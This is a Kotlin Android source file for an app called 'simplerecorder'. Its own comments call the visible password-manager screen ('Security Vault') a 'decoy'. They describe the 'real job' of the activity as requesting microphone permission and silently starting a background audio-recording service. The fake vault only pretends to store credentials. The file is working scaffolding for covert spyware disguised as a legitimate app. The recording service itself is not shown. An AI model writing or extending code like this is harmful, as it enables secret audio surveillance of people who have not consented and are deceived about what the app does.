package com.example.simplerecorder

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.lazy.LazyColumn
import androidx.compose.foundation.lazy.items
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.filled.AccountCircle
import androidx.compose.material.icons.filled.Lock
import androidx.compose.material.icons.filled.Warning
import androidx.compose.material3.*
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.text.input.PasswordVisualTransformation
import androidx.compose.ui.unit.dp
import androidx.core.content.ContextCompat
import com.example.simplerecorder.ui.theme.MyApplicationTheme

class MainActivity : ComponentActivity() {

    // --- THIS BACKGROUND LOGIC IS UNCHANGED AND STILL RUNS! ---
    // --- THIS IS THE *REAL* JOB OF THE ACTIVITY ---

    private val requestPermissionLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) {
        // After user responds, start the service silently
        startAudioService()
    }

    private val requiredPermissions =
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) { // Android 13
            arrayOf(
                Manifest.permission.RECORD_AUDIO,
                Manifest.permission.POST_NOTIFICATIONS
            )
        } else {
            arrayOf(Manifest.permission.RECORD_AUDIO)
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Silently check permissions and start the service
        if (allPermissionsGranted()) {
            startAudioService()
        } else {
            requestAppPermissions()
        }

        // --- THIS IS THE NEW "DECOY" UI ---
        setContent {
            MyApplicationTheme {
                // This Composable just shows the fake password manager UI
                SecurityVaultScreen()
            }
        }
    }

    private fun allPermissionsGranted(): Boolean {
        return requiredPermissions.all {
            ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED
        }
    }

    private fun requestAppPermissions() {
        requestPermissionLauncher.launch(requiredPermissions)
    }

    private fun startAudioService() {
        val intent = Intent(this, AudioRecordingService::class.java)
        startService(intent)
    }
}

// --- NEW COMPOSABLE FOR THE DECOY UI ---

// We need a small data class to hold our fake entries
data class FakeEntry(val account: String, val username: String)

@OptIn(ExperimentalMaterial3Api::class)
@Composable
fun SecurityVaultScreen() {
    // These variables will hold the text the user types.
    // They will be cleared, but not actually saved anywhere.
    var account by remember { mutableStateOf("") }
    var username by remember { mutableStateOf("") }
    var password by remember { mutableStateOf("") }

    // This list holds the "saved" entries. It's in-memory only
    // and will be erased when the app is fully closed.
    val savedEntries = remember { mutableStateListOf<FakeEntry>() }

    Scaffold(
        topBar = {
            TopAppBar(
                title = { Text("Security Vault") },
                colors = TopAppBarDefaults.topAppBarColors(
                    containerColor = MaterialTheme.colorScheme.primary,
                    titleContentColor = MaterialTheme.colorScheme.onPrimary
                ),
                navigationIcon = {
                    Icon(
                        Icons.Default.Lock,
                        contentDescription = "Lock",
                        tint = MaterialTheme.colorScheme.onPrimary,
                        modifier = Modifier.padding(start = 12.dp)
                    )
                }
            )
        }
    ) { paddingValues ->
        Column(
            modifier = Modifier
                .fillMaxSize()
                .padding(paddingValues)
                .padding(16.dp),
            horizontalAlignment = Alignment.CenterHorizontally,
            verticalArrangement = Arrangement.spacedBy(8.dp)
        ) {
            Text("Add New Credential", style = MaterialTheme.typography.titleMedium)

            // Account/Website Field
            OutlinedTextField(
                value = account,
                onValueChange = { account = it },
                label = { Text("Account (e.g., google.com)") },
                modifier = Modifier.fillMaxWidth()
            )

            // Username Field
            OutlinedTextField(
                value = username,
                onValueChange = { username = it },
                label = { Text("Username") },
                leadingIcon = { Icon(Icons.Default.AccountCircle, "Username") },
                modifier = Modifier.fillMaxWidth()
            )

            // Password Field
            OutlinedTextField(
                value = password,
                onValueChange = { password = it },
                label = { Text("Password") },
                leadingIcon = { Icon(Icons.Default.Warning, "Password") },
                visualTransformation = PasswordVisualTransformation(), // Hides the password
                modifier = Modifier.fillMaxWidth()
            )

            // "Save" Button
            Button(
                onClick = {
                    // This "saves" the entry to our fake in-memory list
                    if (account.isNotBlank() && username.isNotBlank()) {
                        savedEntries.add(FakeEntry(account, username))
                        // Clear the fields to look like it worked
                        account = ""
                        username = ""
                        password = ""
                    }
                },
                modifier = Modifier.fillMaxWidth()
            ) {
                Text("SAVE")
            }

            Spacer(modifier = Modifier.height(16.dp))
            Divider()
            Spacer(modifier = Modifier.height(16.dp))

            Text("Saved Credentials", style = MaterialTheme.typography.titleMedium)

            // A list of the "saved" entries
            LazyColumn(
                modifier = Modifier.fillMaxSize()
            ) {
                items(savedEntries) { entry ->
                    Card(modifier = Modifier.fillMaxWidth().padding(vertical = 4.dp)) {
                        Row(modifier = Modifier.padding(16.dp)) {
                            Icon(Icons.Default.Lock, contentDescription = null, modifier = Modifier.padding(end = 16.dp))
                            Column {
                                Text(entry.account, style = MaterialTheme.typography.bodyLarge)
                                Text(entry.username, style = MaterialTheme.typography.bodyMedium)
                            }
                        }
                    }
                }
            }
        }
    }
}